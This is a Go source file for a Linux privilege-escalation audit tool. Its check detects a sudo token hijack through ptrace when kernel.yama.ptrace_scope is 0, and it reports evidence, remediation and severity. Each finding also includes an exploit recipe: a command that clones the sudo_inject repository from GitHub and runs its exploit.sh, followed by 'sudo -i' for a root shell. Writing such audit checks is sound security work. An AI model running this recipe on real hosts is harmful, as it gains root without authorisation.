// Package sudotoken implements check T-03: sudo token hijack via ptrace
// (the nongiach "sudo_inject" technique). It replaces the old "writable sudo
// configuration" check, which reported an impact sudo never actually allows
// (sudo fails closed on any group/world-writable or non-root-owned sudoers file).
//
// The vector this check models: sudo caches a credential ("token") for a short
// window after a successful authentication (default timestamp_timeout, tty-scoped).
// If kernel.yama.ptrace_scope is 0, a process may ptrace other processes of the
// same user, so an attacker with a shell as a sudo-capable user can inject into one
// of that user's shells that holds a live token, re-validate a token for their own
// shell, and run `sudo -i` as root with no password.
//
// Documentation: docs/T-03-sudo-token-hijack.md
package sudotoken

import (
	"regexp"
	"sort"
	"strconv"
	"strings"

	"linumerator/checks/probe"
)

const (
	ptraceScopeFile = "/proc/sys/kernel/yama/ptrace_scope"
	sudoersFile     = "/etc/sudoers"
	sudoersDir      = "/etc/sudoers.d"
	tsDir           = "/run/sudo/ts"
	altTsDir        = "/var/run/sudo/ts"
)

// Check reports whether the sudo-token ptrace-hijack path is open on this host.
func Check() (bool, string) { return scan(probe.System()) }

func scan(t probe.Target) (bool, string) {
	scope, scopeKnown := ptraceScope(t)
	// ptrace_scope 0 (or no Yama at all) lets a process ptrace other, non-child
	// processes of the same user - the mechanism sudo_inject relies on. A scope of
	// 1 restricts ptrace to descendants, which blocks the sibling-shell injection,
	// and 2/3 are tighter still. So anything other than "0 or absent" closes the
	// vector.
	if scopeKnown && scope != 0 {
		return false, "ptrace_scope=" + strconv.Itoa(scope) +
			" restricts ptrace to child processes; the sudo token hijack is blocked"
	}

	uid, groups, idOK := currentIdentity(t)
	distro := osID(t)
	scopeEv := scopeEvidence(scopeKnown) + scopeContext(distro, scope, scopeKnown)

	// Running as root means a full-host audit; otherwise this is the normal case -
	// an unprivileged foothold assessing its own escalation.
	if idOK && uid == 0 {
		return rootAudit(t, scopeEv, distro)
	}
	return footholdAudit(t, scopeEv, groups, distro)
}

// footholdAudit is the unprivileged case: can the user running the scanner take
// root through a cached sudo token? It reports only what an unprivileged process
// can actually substantiate - a live token for this session, or sudo-capable group
// membership - never a guess about other users or other shells.
func footholdAudit(t probe.Target, scopeEv string, groups []string, distro string) (bool, string) {
	admin := adminGroupsOf(groups)
	recipe := exploitCommand(distro)

	switch {
	case liveToken(t):
		// A credential is cached for this very session, so root is one command
		// away even without ptrace; ptrace_scope=0 additionally exposes other
		// shells' tokens.
		f := probe.Finding{
			Path:     ptraceScopeFile,
			Evidence: "a sudo credential is cached for this session ('sudo -n -v' succeeded), and " + scopeEv,
			Actor:    "the current user",
			Gains:    "root",
			Effect:   "run 'sudo -i' now for a root shell with no password; ptrace of same-user shells also exposes any other cached token",
			Command:  "run 'sudo -k' to drop the cached token; set Defaults timestamp_timeout=0",
			Exploit:  "sudo -i   # token already cached for this session",
			Confirm:  "sudo -n -v && echo 'token cached'   # succeeds while a sudo credential is cached",
			Sev:      probe.SevCritical,
		}
		return probe.Verdict(t.Report([]probe.Finding{f}))
	case len(admin) > 0:
		f := probe.Finding{
			Path:     ptraceScopeFile,
			Evidence: "the current user is in sudo-capable group " + strings.Join(admin, ",") + ", and " + scopeEv,
			Actor:    "the current user",
			Gains:    "root",
			Effect:   "if any of this user's shells holds a live sudo token (they ran sudo within timestamp_timeout), inject into it to run sudo as root without their password",
			Command:  "set Defaults timestamp_timeout=0 and tty_tickets; raise kernel.yama.ptrace_scope",
			Exploit:  recipe,
			Confirm:  "id; cat " + ptraceScopeFile + "   # admin group present, and 0 means ptrace of same-user shells is allowed",
			Sev:      probe.SevHigh,
		}
		return probe.Verdict(t.Report([]probe.Finding{f}))
	default:
		// An unprivileged process cannot read the sudoers policy (0440 root) or the
		// token store (0700 root), and sees no admin-group membership, so it cannot
		// show that this user is a sudoer. Reporting a finding here would be a guess;
		// the host-posture angle is covered when the scan runs as root.
		return false, "the current user is not demonstrably sudo-capable" +
			" (no admin-group membership, no cached token); the sudo token hijack needs a sudoer foothold"
	}
}

// rootAudit is the full-host case: enumerate the non-root sudoers that a token
// hijack would target, and fold in the sudo timestamp policy, which can widen the
// window dramatically.
func rootAudit(t probe.Target, scopeEv, distro string) (bool, string) {
	sudoers := map[string]bool{}
	for g := range probe.AdminGroups {
		if g == "root" {
			continue
		}
		for _, m := range t.UnprivilegedMembers(g) {
			sudoers[m] = true
		}
	}
	// Token files corroborate who has a cached credential, and may reveal a sudoer
	// granted by a direct rule rather than an admin group. They are named by the
	// user's uid on some distros (CentOS/RHEL) and by name on others, so resolve.
	tokenHolders := tsTokenUsers(t)
	for _, u := range tokenHolders {
		if u != "root" {
			sudoers[u] = true
		}
	}
	if len(sudoers) == 0 {
		return false, "ptrace unrestricted, but no non-root sudoer was found to hijack"
	}

	ttype, timeout, wide := timestampSettings(t)
	sev, amp := probe.SevHigh, ""
	if wide {
		sev = probe.SevCritical
		if ttype == "global" {
			amp = "; timestamp_type=global shares the token across all of a user's processes, so no same-tty injection is even needed"
		} else {
			amp = "; timestamp_timeout=" + timeout + " keeps tokens valid far beyond the default window"
		}
	}
	corrob := ""
	if len(tokenHolders) > 0 {
		corrob = "; sudo currently holds cached-credential files for: " + strings.Join(tokenHolders, ", ")
	}

	f := probe.Finding{
		Path:     ptraceScopeFile,
		Evidence: scopeEv + ", so any process can ptrace other processes of the same user" + amp + corrob,
		Actor:    "sudoers (" + strings.Join(sortedKeys(sudoers), ", ") + ")",
		Gains:    "root",
		Effect:   "a co-process run by a sudoer who holds a live sudo token can inject into it (sudo_inject) and run sudo as root without a password",
		Command:  "set kernel.yama.ptrace_scope to 1 or higher (persist via /etc/sysctl.d)",
		Confirm:  "id; cat " + ptraceScopeFile + "   # 0 allows ptrace of same-user shells; check for a cached token with: sudo -n -v",
		Exploit:  exploitCommand(distro),
		Sev:      sev,
	}
	return probe.Verdict(t.Report([]probe.Finding{f}))
}

// ptraceScope returns the Yama ptrace_scope value. known is false when the control
// is absent (the kernel lacks Yama, or it is unmounted), which means ptrace is
// unrestricted - the same exposure as an explicit 0.
func ptraceScope(t probe.Target) (val int, known bool) {
	data, err := t.Read(ptraceScopeFile)
	if err != nil {
		return 0, false
	}
	n, err := strconv.Atoi(strings.TrimSpace(data))
	if err != nil {
		return 0, false
	}
	return n, true
}

func scopeEvidence(known bool) string {
	if !known {
		return "the Yama ptrace_scope control is absent (ptrace is unrestricted)"
	}
	return "ptrace_scope is 0 (a process may ptrace other processes of the same user)"
}

// scopeContext notes when a distro that ships a hardened default (ptrace_scope=1)
// has been lowered to 0 - a signal the setting was deliberately weakened.
func scopeContext(distro string, scope int, known bool) string {
	hardenedDefault := map[string]bool{"ubuntu": true, "debian": true, "arch": true, "manjaro": true}
	if known && scope == 0 && hardenedDefault[distro] {
		return " (note: " + distro + " ships ptrace_scope=1 by default, so it was lowered on this host)"
	}
	return ""
}

var uidRe = regexp.MustCompile(`uid=(\d+)`)

// currentIdentity parses `id` for the invoking user's uid and group names. One
// call gives both (the sandbox keys replayed commands by name, so the check must
// not need `id -u` and `id -Gn` to differ).
func currentIdentity(t probe.Target) (uid int, groups []string, ok bool) {
	out, err := t.Command("id")
	if err != nil {
		return 0, nil, false
	}
	m := uidRe.FindStringSubmatch(out)
	if m == nil {
		return 0, nil, false
	}
	uid, _ = strconv.Atoi(m[1])
	if i := strings.Index(out, "groups="); i >= 0 {
		seg := out[i+len("groups="):]
		if sp := strings.IndexByte(seg, ' '); sp >= 0 {
			seg = seg[:sp] // cut a trailing SELinux "context=..." field
		}
		for _, g := range strings.Split(seg, ",") {
			if l := strings.IndexByte(g, '('); l >= 0 {
				if r := strings.IndexByte(g, ')'); r > l {
					groups = append(groups, g[l+1:r])
				}
			}
		}
	}
	return uid, groups, true
}

func adminGroupsOf(groups []string) []string {
	var out []string
	for _, g := range groups {
		if probe.AdminGroups[g] {
			out = append(out, g)
		}
	}
	return out
}

// liveToken reports whether a sudo credential is cached for THIS session. `sudo -n
// -v` validates the timestamp without prompting; success means a token applies now.
func liveToken(t probe.Target) bool {
	_, err := t.Command("sudo", "-n", "-v")
	return err == nil
}

func osID(t probe.Target) string {
	data, err := t.Read("/etc/os-release")
	if err != nil {
		return ""
	}
	for _, line := range strings.Split(data, "\n") {
		if strings.HasPrefix(line, "ID=") {
			return strings.Trim(strings.TrimSpace(strings.TrimPrefix(line, "ID=")), `"`)
		}
	}
	return ""
}

var tsTypeRe = regexp.MustCompile(`timestamp_type\s*=\s*(\w+)`)
var tsTimeoutRe = regexp.MustCompile(`timestamp_timeout\s*=\s*(-?\d+(?:\.\d+)?)`)

// timestampSettings reads timestamp_type / timestamp_timeout from the sudoers
// policy (readable only as root). wide is true when the token window is unusually
// large: a global (not tty-bound) token, or a negative timeout (never expires).
func timestampSettings(t probe.Target) (ttype, timeout string, wide bool) {
	var b strings.Builder
	if d, err := t.Read(sudoersFile); err == nil {
		b.WriteString(uncommented(d))
	}
	for _, e := range t.Entries(sudoersDir) {
		if e.IsDir() {
			continue
		}
		if d, err := t.Read(sudoersDir + "/" + e.Name()); err == nil {
			b.WriteString(uncommented(d))
		}
	}
	text := b.String()
	if m := tsTypeRe.FindStringSubmatch(text); m != nil {
		ttype = m[1]
	}
	if m := tsTimeoutRe.FindStringSubmatch(text); m != nil {
		timeout = m[1]
	}
	if ttype == "global" {
		wide = true
	}
	if f, err := strconv.ParseFloat(timeout, 64); err == nil && f < 0 {
		wide = true
	}
	return ttype, timeout, wide
}

// uncommented drops whole-line comments so a commented-out "# Defaults
// timestamp_type=global" is never read as active.
func uncommented(s string) string {
	var b strings.Builder
	for _, line := range strings.Split(s, "\n") {
		if strings.HasPrefix(strings.TrimSpace(line), "#") {
			continue
		}
		b.WriteString(line)
		b.WriteString("\n")
	}
	return b.String()
}

// tsTokenUsers lists the per-user files in the sudo timestamp store (readable only
// as root). Each entry is a user for whom sudo has cached a credential recently.
// Files are named by uid on some distros (CentOS/RHEL) and by name on others, so a
// numeric name is resolved to the account name when it maps to one.
func tsTokenUsers(t probe.Target) []string {
	ents := t.Entries(tsDir)
	if len(ents) == 0 {
		ents = t.Entries(altTsDir)
	}
	byUID := map[int]string{}
	for _, a := range t.Accounts() {
		byUID[a.UID] = a.Name
	}
	var users []string
	for _, e := range ents {
		if e.IsDir() {
			continue
		}
		name := e.Name()
		if uid, err := strconv.Atoi(name); err == nil {
			if n, ok := byUID[uid]; ok {
				name = n
			}
		}
		users = append(users, name)
	}
	sort.Strings(users)
	return users
}

// exploitCommand prints the sudo_inject recipe, naming the package manager that
// installs gdb on the detected distro.
func exploitCommand(distro string) string {
	install := "sudo apt-get install -y gdb"
	switch distro {
	case "centos", "rhel", "fedora", "rocky", "almalinux", "ol":
		install = "sudo dnf install -y gdb"
	case "arch", "manjaro":
		install = "sudo pacman -S --noconfirm gdb"
	case "alpine":
		install = "sudo apk add gdb"
	}
	return "git clone https://github.com/nongiach/sudo_inject && cd sudo_inject && bash exploit.sh" +
		"   # needs gdb (" + install + ") and a live token in one of your shells; then: sudo -i"
}

func sortedKeys(m map[string]bool) []string {
	out := make([]string, 0, len(m))
	for k := range m {
		out = append(out, k)
	}
	sort.Strings(out)
	return out
}
